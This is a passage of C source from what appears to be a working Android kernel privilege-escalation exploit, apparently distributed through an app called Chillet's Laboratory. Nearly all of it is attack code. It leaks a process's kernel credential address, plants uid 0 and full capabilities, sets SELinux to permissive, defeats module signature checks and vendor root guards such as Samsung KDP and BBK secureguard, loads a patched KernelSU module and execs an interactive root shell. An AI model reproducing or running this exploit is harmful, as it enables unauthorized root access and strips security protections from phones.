    if (fclose(out) != 0 && werr == 0)
        werr = errno;
    if (werr != 0)
    {
        unlink(tmp);
        logf("ERR=write:%d\n", werr);
        free(tmp);
        free(data);
        return 1;
    }
    if (rename(tmp, argv[2]) != 0)
    {
        int e = errno;

        unlink(tmp);
        logf("ERR=write:%d\n", e);
        free(tmp);
        free(data);
        return 1;
    }
    free(tmp);
    free(data);
    logf("PATCHED=%d MISSING=%d VERMAGIC=%s\n", patched, missing, vermagic);
    return 0;
}

static int ksu_module_live(void)
{
    FILE *f = fopen("/proc/modules", "r");
    char line[256];
    int live = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f))
    {
        if (!strncmp(line, "kernelsv ", 9) ||
            !strncmp(line, "kernelsu ", 9))
        {
            live = 1;
            break;
        }
    }
    fclose(f);
    return live;
}

/*
 * The child execs this binary so that it owns a private real cred.  The exec
 * allocation is captured from the kmem trace; the child then blocks on fd 3
 * and reports readiness on fd 4.  On success it returns the cred address and
 * hands the pipe fds to the caller.
 */
static unsigned long long leak_cred(unsigned char *raw,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    int shell_mode,
                                    unsigned long long *task_out)
{
    for (int attempt = 0; attempt < 4; attempt++)
    {
        int go[2], st[2];
        pid_t p;
        long n;
        int c = 0, hello = 0, tc = 0;
        unsigned long long R = 0, site = 0, task = 0;

        if (pipe(go) || pipe(st))
            return 0;
        /*
         * Start tracing before fork so copy_process()'s task_struct
         * allocation is in the buffer.  The exec cred allocation follows.
         */
        trace_start();
        p = fork();
        if (p == 0)
        {
            int g2, s2;
            char ch;

            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            pin(g_cpu);
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                const char *cmode = shell_mode ? "shell" : (g_fake_stage ? "fake" : "verify");
                char *const av[] = {(char *)"/proc/self/exe", (char *)"wait",
                                    (char *)cmode,
                                    g_samsung_stage ? (char *)"samsung" : NULL,
                                    NULL};
                execve("/proc/self/exe", av, cve_child_env());
            }
            _exit(127);
        }
        if (p < 0)
        {
            close(go[0]);
            close(go[1]);
            close(st[0]);
            close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        usleep(50000);
        trace_stop();
        n = read_cpu(g_cpu, raw, 48u << 20);
        if (n > 0)
        {
            c = scan_cred_allocs(raw, (size_t)n, (int)p, &site, &R);
            tc = scan_task_allocs(raw, (size_t)n, getpid(), &task);
        }
        if (R && (!g_fake_stage || task))
        {
            struct pollfd pf = {.fd = st[0], .events = POLLIN};

            if (poll(&pf, 1, 2000) > 0 &&
                read(st[0], &hello, sizeof(hello)) == sizeof(hello) &&
                hello == CHILD_HELLO)
            {
                logf("[cred] attempt=%d child=%d R=%#llx site_off=%#llx "
                     "recs=%d task=%#llx task_recs=%d\n",
                     attempt, p, R, site & 0xfffULL, c, task, tc);
                *out_pid = p;
                *out_go = go[1];
                *out_st = st[0];
                *task_out = task;
                return R;
            }
        }
        logf("[cred] attempt=%d child=%d R=%#llx hello=%#x recs=%d "
             "task=%#llx task_recs=%d failed\n",
             attempt, p, R, hello, c, task, tc);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

/*
 * Samsung KDP-safe exec setup.  The worker has a real, uid-0 cred here, so
 * it can move to the init domain while SELinux is still permissive.  The
 * private mount namespace is essential: the bind mount must never outlive
 * this worker or the next real logcat call would execute ksud.
 */
static void samsung_worker_setup(void)
{
    int cfd = open("/proc/self/attr/current", O_WRONLY);

    if (cfd >= 0)
    {
        (void)!write(cfd, "u:r:init:s0", 11);
        close(cfd);
    }
    else
        logf("[samsung] init-domain switch failed errno=%d\n", errno);

    if (unshare(CLONE_NEWNS) == 0)
    {
        (void)mount(NULL, "/", NULL, MS_REC | MS_PRIVATE, NULL);
        if (mount("/data/local/tmp/w/ksud", "/system/bin/logcat", NULL,
                  MS_BIND, NULL) != 0)
            logf("[samsung] bind mount failed errno=%d\n", errno);
        else
            logf("[samsung] bind mount active (/system/bin/logcat -> ksud)\n");
    }
    else
        logf("[samsung] unshare failed errno=%d\n", errno);
}

static int wait_child_main(const char *mode, int samsung)
{
    struct child_report rep;
    struct cve_go_msg go;
    char ch;
    int hello = CHILD_HELLO;

    (void)signal(SIGPIPE, SIG_IGN);
    pin(g_cpu);
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
    {
        child_restore_enforcing();
        _exit(130);
    }
    if (read_full(3, &go, sizeof(go)) != 0)
    {
        child_restore_enforcing();
        _exit(131);
    }

    {
        const char *ksu = getenv("CVE_KSU_MODE");

        if (ksu && !strcmp(ksu, "1"))
        {
            const char *ko = getenv("CVE_KSU_PATCHED");
            int fd = -1, fe = 0;
            long rc = -1;

            memset(&rep, 0, sizeof(rep));
            rep.magic = CHILD_MAGIC;
            rep.uid = (int)syscall(SYS_getuid);
            rep.euid = (int)syscall(SYS_geteuid);

            errno = 0;
            {
                long sf_ret = syscall(SYS_setfsuid, 0);
                int sf_errno = errno;
                long sfg_ret;

                errno = 0;
                sfg_ret = syscall(SYS_setfsgid, 0);
                {
                    int sfg_errno = errno;
                    int cur_fsuid = (int)syscall(SYS_setfsuid, -1);
                    int cur_fsgid = (int)syscall(SYS_setfsgid, -1);

                    logf("[child] setfsuid/setfsgid 0: prev=%ld/%ld errno=%d/%d "
                         "fsuid=%d fsgid=%d uid=%d euid=%d\n",
                         sf_ret, sfg_ret, sf_errno, sfg_errno,
                         cur_fsuid, cur_fsgid,
                         (int)syscall(SYS_getuid), (int)syscall(SYS_geteuid));
                }
            }

            {
                struct bsp_msg bm;
                unsigned long long slide = go.slide;
                unsigned long long mod = 0, text_base = 0, text_size = 0;
                unsigned long long data_base = 0, data_size = 0;
                unsigned long long kp = 0, pre = 0;
                unsigned long long nlist = go.notify_list;
                const char *lo = getenv("LEAK_ONLY");
                int leak_only = (lo && lo[0] == '1');
                int walked = -1;

                logf("[rd] begin leak_only=%d slide=%#llx modules=%#llx\n",
                     leak_only, slide, go.modules + slide);
                if (rd_setup() == 0)
                    walked = rd_find_module(go.modules, slide, &mod,
                                            &text_base, &text_size,
                                            &data_base, &data_size);
                if (walked == 0)
                {
                    logf("[rd] found hooks_defend mod=%#llx text=%#llx "
                         "textsz=%#llx data=%#llx datasz=%#llx\n",
                         mod, text_base, text_size, data_base, data_size);
                    kp = rd_find_load_kprobe(go.load_module, slide,
                                             text_base, data_base,
                                             data_size, &pre);
                    logf("[rd] load_module kprobe=%#llx pre_handler=%#llx\n",
                         kp, pre);
                }
                else
                    logf("[rd] module walk failed (%d)\n", walked);

                if (leak_only)
                {
                    memset(&bm, 0, sizeof(bm));
                    bm.magic = BSP_MSG_MAGIC;
                    bm.arg = 0;
                    (void)write(4, &bm, sizeof(bm));
                    (void)read_full(3, &ch, 1);
                    memset(&bm, 0, sizeof(bm));
                    bm.magic = BSP_MSG_MAGIC2;
                    bm.arg = 0;
                    (void)write(4, &bm, sizeof(bm));
                    (void)read_full(3, &ch, 1);
                    rep.ksu_ret = -777;
                    rep.ksu_errno = 0;
                    child_restore_enforcing();
                    (void)write(4, &rep, sizeof(rep));
                    close(4);
                    logf("[rd] leak-only done\n");
                    _exit(0);
                }

                memset(&bm, 0, sizeof(bm));
                bm.magic = BSP_MSG_MAGIC;
                bm.arg = kp ? kp + 0x40 : 0;
                if (write(4, &bm, sizeof(bm)) != (ssize_t)sizeof(bm))
                    logf("[bsp] phase1 write failed errno=%d\n", errno);
                if (read_full(3, &ch, 1) != 0)
                    logf("[bsp] phase1 ack failed errno=%d\n", errno);

                if (kp)
                {
                    unsigned long long after = rd_u64(kp + 0x40);

                    logf("[rd] pre_handler before=%#llx after=%#llx\n",
                         pre, after);
                }

                memset(&bm, 0, sizeof(bm));
                bm.magic = BSP_MSG_MAGIC2;
                bm.arg = 1;
                if (write(4, &bm, sizeof(bm)) != (ssize_t)sizeof(bm))
                    logf("[bsp] phase2 write failed errno=%d\n", errno);
                if (read_full(3, &ch, 1) != 0)
                    logf("[bsp] phase2 ack failed errno=%d\n", errno);
                if (nlist)
                {
                    for (int t = 0; t < 8; t++)
                    {
                        unsigned long long h = rd_u64(nlist + slide +
                                                      MODULE_NOTIFY_HEAD);

                        memset(&bm, 0, sizeof(bm));
                        bm.magic = BSP_MSG_MAGIC3;
                        bm.arg = h;
                        if (write(4, &bm, sizeof(bm)) !=
                            (ssize_t)sizeof(bm))
                        {
                            logf("[bsp] notify check write failed errno=%d\n",
                                 errno);
                            break;
                        }
                        if (read_full(3, &ch, 1) != 0)
                        {
                            logf("[bsp] notify check ack failed errno=%d\n",
                                 errno);
                            break;
                        }
                        logf("[rd] notify head check %d = %#llx\n", t + 1, h);
                        if (ch == 'F')
                            break;
                    }
                }
            }

            if (!ko || !*ko)
            {
                rep.ksu_ret = -2;
                logf("[-] child: CVE_KSU_PATCHED missing\n");
            }
            else if ((fd = open(ko, O_RDONLY | O_CLOEXEC)) < 0)
            {
                fe = errno;
                rep.ksu_ret = -3;
                rep.ksu_errno = fe;
                logf("[-] child: open %s failed errno=%d\n", ko, fe);
            }
            else
            {
                off_t ko_len = lseek(fd, 0, SEEK_END);
                int cmode_ok = 0;

                lseek(fd, 0, SEEK_SET);

                (void)bsp_set("def_on", "0");
                if (bsp_set("compile_mode", "1") == 0)
                    cmode_ok = 1;
                logf("[bsp] compile_mode ok=%d\n", cmode_ok);

                if (cmode_ok)
                {
                    int i, disarmed = 0;

                    ensure_debugfs();
                    for (i = 0; i < 40 && !disarmed; i++)
                    {
                        int kfd = open("/sys/kernel/debug/kprobes/enabled",
                                       O_WRONLY | O_CLOEXEC);
                        if (kfd >= 0)
                        {
                            ssize_t wr = write(kfd, "0", 1);
                            close(kfd);
                            if (wr == 1)
                                disarmed = 1;
                        }
                    }
                    {
                        char eb[16] = {0};
                        int kfd = open("/sys/kernel/debug/kprobes/enabled",
                                       O_RDONLY | O_CLOEXEC);
                        if (kfd >= 0)
                        {
                            (void)read(kfd, eb, sizeof(eb) - 1);
                            close(kfd);
                        }
                        logf("[bsp] kprobe disarm=%d enabled='%s'\n",
                             disarmed, eb);
                    }
                }

                errno = 0;
                rc = syscall(SYS_finit_module, fd, "allow_shell=1", 0);
                fe = errno;
                logf("[child] finit_module(%s)=%ld errno=%d uid=%d euid=%d\n",
                     ko, rc, fe, rep.uid, rep.euid);

                if (rc != 0 && ko_len > 0 && cmode_ok)
                {
                    int t;

                    for (t = 0; t < 60 && rc != 0; t++)
                    {
                        lseek(fd, 0, SEEK_SET);
                        errno = 0;
                        rc = syscall(SYS_finit_module, fd, "allow_shell=1", 0);
                        fe = errno;
                        if ((t & 7) == 7 || rc == 0)
                            logf("[bsp] finit retry %d ret=%ld errno=%d\n",
                                 t + 1, rc, fe);
                    }
                }

                if (rc != 0 && ko_len > 0)
                {
                    static const char *const steps[][2] = {
                        {"insko_dfd_on", "0"},
                        {"unlocked", "1"},
                        {"vroot_authed", "1"},
                        {"em_authed", "1"},
                        {"rem_authed", "1"},
                        {"def_on", "0"},
                    };
                    unsigned si;

                    for (si = 0;
                         si < sizeof(steps) / sizeof(steps[0]) && rc != 0;
                         si++)
                    {
                        long rc3;
                        int fe3;

                        if (bsp_set(steps[si][0], steps[si][1]) != 0)
                            continue;
                        lseek(fd, 0, SEEK_SET);
                        errno = 0;
                        rc3 = syscall(SYS_finit_module, fd, "allow_shell=1",
                                      0);
                        fe3 = errno;
                        logf("[bsp] finit after %s <- %s ret=%ld errno=%d\n",
                             steps[si][0], steps[si][1], rc3, fe3);
                        if (rc3 == 0)
                        {
                            rc = 0;
                            fe = 0;
                        }
                    }
                }
                if (rc != 0 && ko_len > 0)
                {
                    void *ko_buf = malloc((size_t)ko_len);

                    if (ko_buf)
                    {
                        ssize_t rd = pread(fd, ko_buf, (size_t)ko_len, 0);

                        if (rd == ko_len)
                        {
                            errno = 0;
                            {
                                long rc2 = syscall(SYS_init_module, ko_buf,
                                                   (unsigned long)ko_len,
                                                   "allow_shell=1");
                                int fe2 = errno;

                                logf("[child] fallback init_module=%ld "
                                     "errno=%d\n", rc2, fe2);
                                if (rc2 == 0)
                                {
                                    rc = 0;
                                    fe = 0;
                                }
                            }
                        }
                        free(ko_buf);
                    }
                }
                close(fd);
                rep.ksu_ret = (int)rc;
                rep.ksu_errno = fe;
            }
            if (rep.ksu_ret != 0)
                child_restore_enforcing();
            (void)write(4, &rep, sizeof(rep));
            close(4);
            _exit(rep.ksu_ret == 0 ? 0 : 2);
        }
    }
    close(3);

    memset(&rep, 0, sizeof(rep));
    rep.magic = CHILD_MAGIC;
    rep.uid = (int)syscall(SYS_getuid);
    rep.euid = (int)syscall(SYS_geteuid);
    logf("[child] woke uid=%d euid=%d mode=%s\n", rep.uid, rep.euid, mode);

    if (!strcmp(mode, "fake"))
    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};
        pid_t w;
        int st = 0;

        /*
         * task->cred is the fake cred, but task->real_cred still points at
         * the original one.  Calling setuid() here trips commit_creds()'s
         * BUG_ON(task->cred != task->real_cred).  fork() runs copy_creds(),
         * which gives the worker a fresh cred with cred == real_cred and a
         * real SELinux blob, so the worker can normalize safely.
         */
        logf("[fake] parent uid=%d euid=%d; forking worker\n",
             rep.uid, rep.euid);
        w = fork();
        if (w == 0)
        {
            char *const av[] = {(char *)"sh",
                                (char *)"/data/local/tmp/ksu_stage.sh", NULL};
            long sg = 0, su = 0;
            uid_t ru = 0, eu = 0, suid = 0;
            int se = 0;

            /*
             * The fake cred already carries uid=euid=0 and the full
             * capability set, so the worker is root on its first
             * instruction.  Issuing setresgid/setuid here would only ask a
             * vendor credential guard to look at a task whose uid was
             * planted, which is what we are avoiding (see the zero path).
             */
            if (rep.euid != 0)
            {
                errno = 0;
                sg = syscall(SYS_setresgid, 0, 0, 0);
                se = errno;
                logf("[fake] worker setresgid(0)=%ld errno=%d\n", sg, se);
                errno = 0;
                su = syscall(SYS_setuid, 0);
                se = errno;
            }
            else
            {
                logf("[fake] worker already uid=0 euid=0; no setuid\n");
            }
            getresuid(&ru, &eu, &suid);
            rep.setuid_ret = (int)su;
            rep.setuid_errno = se;
            rep.ruid = (int)ru;
            rep.reuid = (int)eu;
            rep.rsuid = (int)suid;
            rep.skipped = rep.euid == 0;
            (void)write(4, &rep, sizeof(rep));
            close(4);
            logf("[fake] worker setuid(0)=%d errno=%d resuid=%d/%d/%d%s\n",
                 rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid,
                 rep.rsuid, rep.skipped ? " (planted)" : "");
            if (su != 0 || rep.reuid != 0)
                _exit(4);
            if (samsung)
            {
                logf("[samsung] worker uid=%d euid=%d; preparing KDP-safe exec\n",
                     rep.uid, rep.euid);
                samsung_worker_setup();
            }
            execve("/system/bin/sh", av, envp);
            _exit(127);
        }
        if (w < 0)
        {
            rep.setuid_ret = -1;
            rep.setuid_errno = errno;
            (void)write(4, &rep, sizeof(rep));
        }
        close(4);
        if (w > 0)
            waitpid(w, &st, 0);
        logf("[fake] worker exit=%#x\n", st);
        _exit(0);
    }

    /*
     * Mode 0 zeroes uid+gid before the child runs, so getuid() must be 0.
     */
    if (rep.uid != 0 && rep.euid != 0)
    {
        rep.setuid_ret = -1;
        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[-] child uid=%d euid=%d: cred writes did not land\n",
             rep.uid, rep.euid);
        _exit(3);
    }

    /*
     * The zero plant writes uid/gid and then euid/egid in place, so the
     * child wakes with the state setuid(0) would have produced: uid 0,
     * euid 0, saved uid still 2000.  It execs directly.  No credential
     * syscall is issued on purpose: vendor root guards (BBK secureguard and
     * relatives) hook setuid/sys_exit and kill the task when a non-root
     * caller raises its effective uid, and the kill is silent (the parent
     * sees exit status 0, no report).  The planted euid also gives execve
     * the full capability set through handle_privileged_root().
     *
     * The fallback is only for a build whose euid write did not land; the
     * parent retries it, so euid is normally already 0 here.
     */
    if (rep.euid != 0)
    {
        errno = 0;
        {
            long sg = syscall(SYS_setresgid, 0, 0, 0);

            logf("[child] setresgid(0)=%ld errno=%d\n", sg, errno);
        }
        errno = 0;
        rep.setuid_ret = (int)syscall(SYS_setuid, 0);
        rep.setuid_errno = errno;
        logf("[!] euid plant missed; fell back to setuid(0)\n");
    }
    else
    {
        rep.setuid_ret = 0;
        rep.setuid_errno = 0;
        rep.skipped = 1;
        logf("[child] already uid=0 euid=0; no setuid(0)\n");
    }
    {
        uid_t ru = 0, eu = 0, su = 0;

        getresuid(&ru, &eu, &su);
        rep.ruid = (int)ru;
        rep.reuid = (int)eu;
        rep.rsuid = (int)su;
    }
    (void)write(4, &rep, sizeof(rep));
    close(4);
    logf("[child] setuid(0)=%d errno=%d resuid=%d/%d/%d%s\n",
         rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid, rep.rsuid,
         rep.skipped ? " (planted)" : "");
    if (rep.reuid != 0)
    {
        logf("[-] not euid 0; not running a shell\n");
        _exit(4);
    }

    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};

        if (!strcmp(mode, "shell"))
        {
            char *const av[] = {(char *)"sh", (char *)"-c",
                                (char *)"id; echo ROOT_SHELL_OK; exec sh -i",
                                NULL};

            execve("/system/bin/sh", av, envp);
        }
        else
        {
            char *const av[] = {(char *)"sh", (char *)"-c",
                                (char *)"id; cat /proc/self/attr/current 2>/dev/null; "
                                        "echo ROOT_SHELL_OK",
                                NULL};

            execve("/system/bin/sh", av, envp);
        }
    }
    logf("[-] shell exec failed errno=%d\n", errno);
    _exit(5);
}

static void detect_device(void)
{
    struct utsname u;
    char dev[PROP_VALUE_MAX];

    if (uname(&u) == 0)
        snprintf(g_kernel, sizeof(g_kernel), "%s", u.release);

    dev[0] = '\0';
    if (__system_property_get("ro.product.device", dev) > 0 && dev[0])
        snprintf(g_device, sizeof(g_device), "%s", dev);
}

static void print_usage(const char *argv0)
{
    fprintf(stderr,
            "usage: %s --conf <conf> [--protocol N] [--samsung] [--force]"
            " [ids|leak|shell|fake|permissive] [target|selfcheck|probe|cpu N]\n",
            argv0 ? argv0 : "timer");
}

/*
 * The app and the binary are shipped separately: the app can download a new
 * timer without being updated itself.  Older apps start the binary without
 * --conf (and without --protocol), which would otherwise make it run a plant
 * with the wrong/absent kernel profile.  Refuse loudly instead so the log the
 * old app displays tells the user to update Chillet's Laboratory.
 */
static void old_app_notice(int app_protocol)
{
    logf("\n");
    logf("============================================================\n");
    logf("[!] BREAKING CHANGE: Chillet's Laboratory app is too old\n");
    logf("[!] OLD_APP_DETECTED app_protocol=%d required=%d\n",
         app_protocol, APP_PROTOCOL);
    /*
     * Machine-readable handshake.  The app probes an installed binary by
     * scanning for this literal, so it must stay a real string constant.
     */
    logf("[!] %s\n", TIMER_PROTOCOL_MARKER);
    logf("============================================================\n");
    logf("This timer build reads its kernel constants from conf files and\n");
    logf("must be started with --conf and --protocol. The app that started\n");
    logf("it did not, so it predates the conf-driven update.\n");
    logf("\n");
    logf("Update Chillet's Laboratory to the latest version, then install the exploit\n");
    logf("again with \"Download exploit\" (or Prepare).\n");
    logf("Refusing to run without a profile: doing so could panic the kernel.\n");
    logf("============================================================\n");
}


static void confirm_victim_reaped(void)
{
    int st;

    if (g_last_victim <= 0)
        return;
    if (waitpid(g_last_victim, &st, WNOHANG) == 0)
    {
        kill(g_last_victim, SIGKILL);
        waitpid(g_last_victim, &st, 0);
    }
}

static int send_go_msg(int fd, char cmd)
{
    struct cve_go_msg gm;

    memset(&gm, 0, sizeof(gm));
    gm.slide = g_slide;
    gm.notify_list = MODULE_NOTIFY_LIST_STATIC;
    gm.modules = MODULES_STATIC;
    gm.load_module = LOAD_MODULE_STATIC;
    gm.cmd = cmd;
    if (write(fd, &gm, sizeof(gm)) != (ssize_t)sizeof(gm))
    {
        logf("[!] child wake write failed errno=%d\n", errno);
        return -1;
    }
    return 0;
}

static int run_ksu_chain(pid_t C, unsigned long long R, int go_fd, int st_fd,
                         unsigned char *raw)
{
    const char *ko, *po, *sy, *kr, *ksu_mode;
    struct plant_res r;
    struct child_report rep;
    ssize_t rn = -1;
    int a;

    ksu_mode = getenv("CVE_KSU_MODE");
    if (!ksu_mode || strcmp(ksu_mode, "1"))
        return -1;

    memset(&r, 0, sizeof(r));
    vr_neutralize(raw);

    ko = getenv("CVE_KSU_KO");
    po = getenv("CVE_KSU_PATCHED");
    sy = getenv("CVE_KSU_SYMS");
    kr = getenv("CVE_KREL");
    if (!kr || !*kr)
    {
        static char relbuf[128];
        struct utsname relu;

        if (uname(&relu) == 0)
        {
            snprintf(relbuf, sizeof(relbuf), "%s", relu.release);
            kr = relbuf;
            logf("[ksu] CVE_KREL fallback=%s\n", kr);
        }
    }
    if (!ko || !po || !sy || !kr)
    {
        logf("[-] KSU env missing\n");
        if (g_held)
            park_forever("ksu env missing; held zombies");
        return 1;
    }
    {
        char sbuf[32];
        char *av[7];

        snprintf(sbuf, sizeof(sbuf), "%#llx", g_slide);
        av[0] = (char *)"ko_patch";
        av[1] = (char *)ko;
        av[2] = (char *)po;
        av[3] = (char *)sy;
        av[4] = sbuf;
        av[5] = (char *)kr;
        av[6] = NULL;
        logf("[ksu] ko_patch slide=%s release=%s\n", sbuf, kr);
        if (ko_patch_cli(6, av) != 0)
        {
            logf("[-] ko_patch failed\n");
            if (g_held)
                park_forever("ko_patch failed; held zombies");
            return 1;
        }
    }

    memset(&r, 0, sizeof(r));
    for (a = 0; a < 6; a++)
    {
        unsigned long long ce;

        logf("[+] cap plant attempt %d/6\n", a + 1);
        pool_reset();
        memset(&r, 0, sizeof(r));
        run_plant(R + CRED_CAP_EFFECTIVE, 1, PLANT_PTR, &r, raw);
        if (!r.ok)
            continue;
        ce = read_pid_status_hex(C, "CapEff");
        if (ce & 0x10000ULL)
        {
            logf("[ksu] cap_effective <- %#llx verified (CAP_SYS_ADMIN=%d)\n",
                 ce, (ce & 0x200000ULL) ? 1 : 0);
            break;
        }
        logf("[!] cap verify miss ce=%#llx plant=%d\n", ce, a + 1);
    }
    if (a == 6)
    {
        if (g_held)
            park_forever("no verified cap plant");
        confirm_victim_reaped();
        logf("KSU_CHAIN_FAIL\n");
        return 1;
    }

    if (SIG_ENFORCE_STATIC)
    {
        memset(&r, 0, sizeof(r));
        for (a = 0; a < 6; a++)
        {
            logf("[+] sigchk plant attempt %d/6\n", a + 1);
            pool_reset();
            memset(&r, 0, sizeof(r));
            run_plant(0, 1, PLANT_SIGCHK, &r, raw);
            if (!r.ok)
                continue;
            logf("[ksu] sig_enforce plant attempt %d done\n", a + 1);
            break;
        }
        if (a == 6)
        {
            if (g_held)
                park_forever("no verified sigchk plant");
            confirm_victim_reaped();
            logf("KSU_CHAIN_FAIL\n");
            return 1;
        }
    }
    else
        logf("[ksu] sig_enforce not in profile; skipping signature gate\n");

    if (MODULE_BLACKLIST_STATIC)
    {
        memset(&r, 0, sizeof(r));
        for (a = 0; a < 6; a++)
        {
            logf("[+] blacklist plant attempt %d/6\n", a + 1);
            pool_reset();
            memset(&r, 0, sizeof(r));
            run_plant(0, 1, PLANT_BLACKLIST, &r, raw);
            if (!r.ok)
                continue;
            logf("[ksu] module_blacklist plant attempt %d done\n", a + 1);
            break;
        }
        if (a == 6)
        {
            if (g_held)
                park_forever("no verified blacklist plant");
            confirm_victim_reaped();
            logf("KSU_CHAIN_FAIL\n");
            return 1;
        }
    }

    memset(&r, 0, sizeof(r));
    for (a = 0; a < 3 && !r.ok; a++)
    {
        logf("[+] loader uid/gid plant attempt %d/3\n", a + 1);
        pool_reset();
        memset(&r, 0, sizeof(r));
        run_plant(R + CRED_UID_OFF, 1, PLANT_ZERO, &r, raw);
    }
    if (!r.ok)
        park_forever("no loader uid/gid plant");

    if (KPTR_RESTRICT_STATIC)
    {
        memset(&r, 0, sizeof(r));
        for (a = 0; a < 3 && !r.ok; a++)
        {
            logf("[+] kptr_restrict plant attempt %d/3\n", a + 1);
            pool_reset();
            memset(&r, 0, sizeof(r));
            run_plant(KPTR_RESTRICT_STATIC + g_slide, 1, PLANT_ZERO,
                      &r, raw);
        }
        logf("[bsp] kptr_restrict=%d plant_ok=%d\n",
             read_int_file("/proc/sys/kernel/kptr_restrict"), r.ok);
    }

    if (PERF_PARANOID_STATIC)
    {
        memset(&r, 0, sizeof(r));
        for (a = 0; a < 3 && !r.ok; a++)
        {
            logf("[+] perf_event_paranoid plant attempt %d/3\n", a + 1);
            pool_reset();
            memset(&r, 0, sizeof(r));
            run_plant(PERF_PARANOID_STATIC + g_slide, 1, PLANT_ZERO,
                      &r, raw);
        }
        logf("[bsp] perf_event_paranoid=%d plant_ok=%d\n",
             read_int_file("/proc/sys/kernel/perf_event_paranoid"), r.ok);
    }

    for (a = 0; a < 6; a++)
    {
        int enforce;

        logf("[+] selinux plant attempt %d/6\n", a + 1);
        pool_reset();
        memset(&r, 0, sizeof(r));
        run_plant(0, 1, PLANT_SELINUX, &r, raw);
        if (!r.ok)
            continue;
        enforce = read_int_file("/sys/fs/selinux/enforce");
        if (enforce == 0)
        {
            logf("[ksu] selinux permissive, slide=%#llx verified\n", g_slide);
            break;
        }
        logf("[!] selinux verify miss enforce=%d plant=%d\n", enforce, a + 1);
    }
    if (a == 6)
    {
        if (g_held)
            park_forever("no verified selinux plant");
        confirm_victim_reaped();
        logf("KSU_CHAIN_FAIL\n");
        return 1;
    }

    {
        struct cve_go_msg gm;
        struct bsp_msg bm;
        struct pollfd pf;
        unsigned long long dbase = 0;
        ssize_t bn;
        int released = 0;
        int need_notify = 0;
        int verified = 0;

        memset(&gm, 0, sizeof(gm));
        gm.slide = g_slide;
        gm.notify_list = MODULE_NOTIFY_LIST_STATIC;
        gm.modules = MODULES_STATIC;
        gm.load_module = LOAD_MODULE_STATIC;
        gm.cmd = 'A';
        if (write(go_fd, &gm, sizeof(gm)) != (ssize_t)sizeof(gm))
            logf("[!] child wake write failed errno=%d\n", errno);

        pf.fd = st_fd;
        pf.events = POLLIN;
        pf.revents = 0;

        memset(&bm, 0, sizeof(bm));
        bn = -1;
        if (poll(&pf, 1, 30000) > 0)
            bn = read(st_fd, &bm, sizeof(bm));
        if (bn == (ssize_t)sizeof(bm) && bm.magic == BSP_MSG_MAGIC)
        {
            dbase = bm.arg;
            logf("[bsp] child reports gate pre_handler=%#llx\n", dbase);
            if (dbase)
            {
                memset(&r, 0, sizeof(r));
                for (a = 0; a < 5 && !r.ok; a++)
                {
                    pool_reset();
                    memset(&r, 0, sizeof(r));
                    run_plant(dbase, 1, PLANT_ZERO, &r, raw);
                }
                logf("[bsp] gate pre_handler zero @%#llx ok=%d\n",
                     dbase, r.ok);
            }
        }
        else
            logf("[bsp] phase1 missing (n=%zd magic=%#x)\n", bn, bm.magic);
        if (write(go_fd, "B", 1) != 1)
            logf("[!] phase1 ack failed errno=%d\n", errno);

        memset(&bm, 0, sizeof(bm));
        pf.revents = 0;
        bn = -1;
        if (poll(&pf, 1, 60000) > 0)
            bn = read(st_fd, &bm, sizeof(bm));
        if (bn == (ssize_t)sizeof(bm) && bm.magic == BSP_MSG_MAGIC2)
        {
            need_notify = (bm.arg & 1) && MODULE_NOTIFY_LIST_STATIC;
            verified = 0;

            logf("[bsp] child phase2 need_slots=%llu\n", bm.arg);
            if (need_notify)
            {
                for (a = 0; a < 3; a++)
                {
                    pool_reset();
                    memset(&r, 0, sizeof(r));
                    run_plant(MODULE_NOTIFY_LIST_STATIC + g_slide +
                                  MODULE_NOTIFY_HEAD,
                              1, PLANT_ZERO, &r, raw);
                    logf("[bsp] notify clear attempt %d ok=%d\n",
                         a + 1, r.ok);
                }
            }
            if ((bm.arg & 2) && dbase)
            {
                memset(&r, 0, sizeof(r));
                for (a = 0; a < 3 && !r.ok; a++)
                {
                    pool_reset();
                    memset(&r, 0, sizeof(r));
                    run_plant(dbase + BSP_STATE_SLOTS, 1, PLANT_ZERO,
                              &r, raw);
                }
                memset(&r, 0, sizeof(r));
                for (a = 0; a < 3 && !r.ok; a++)
                {
                    pool_reset();
                    memset(&r, 0, sizeof(r));
                    run_plant(dbase + BSP_STATE_MAP, 1, PLANT_ZERO,
                              &r, raw);
                }
                logf("[bsp] state slots zeroed\n");
            }
            if (need_notify)
            {
                for (a = 0; a < 8; a++)
                {
                    memset(&bm, 0, sizeof(bm));
                    pf.revents = 0;
                    bn = -1;
                    if (write(go_fd, "C", 1) != 1)
                    {
                        logf("[!] notify check request failed errno=%d\n",
                             errno);
                        break;
                    }
                    if (poll(&pf, 1, 10000) > 0)
                        bn = read(st_fd, &bm, sizeof(bm));
                    if (bn != (ssize_t)sizeof(bm) ||
                        bm.magic != BSP_MSG_MAGIC3)
                    {
                        logf("[bsp] notify verify missing "
                             "(n=%zd magic=%#x)\n", bn, bm.magic);
                        break;
                    }
                    logf("[bsp] notify head check %d = %#llx\n",
                         a + 1, bm.arg);
                    if (bm.arg == 0)
                    {
                        verified = 1;
                        if (write(go_fd, "F", 1) != 1)
                            logf("[!] notify release failed errno=%d\n",
                                 errno);
                        released = 1;
                        break;
                    }
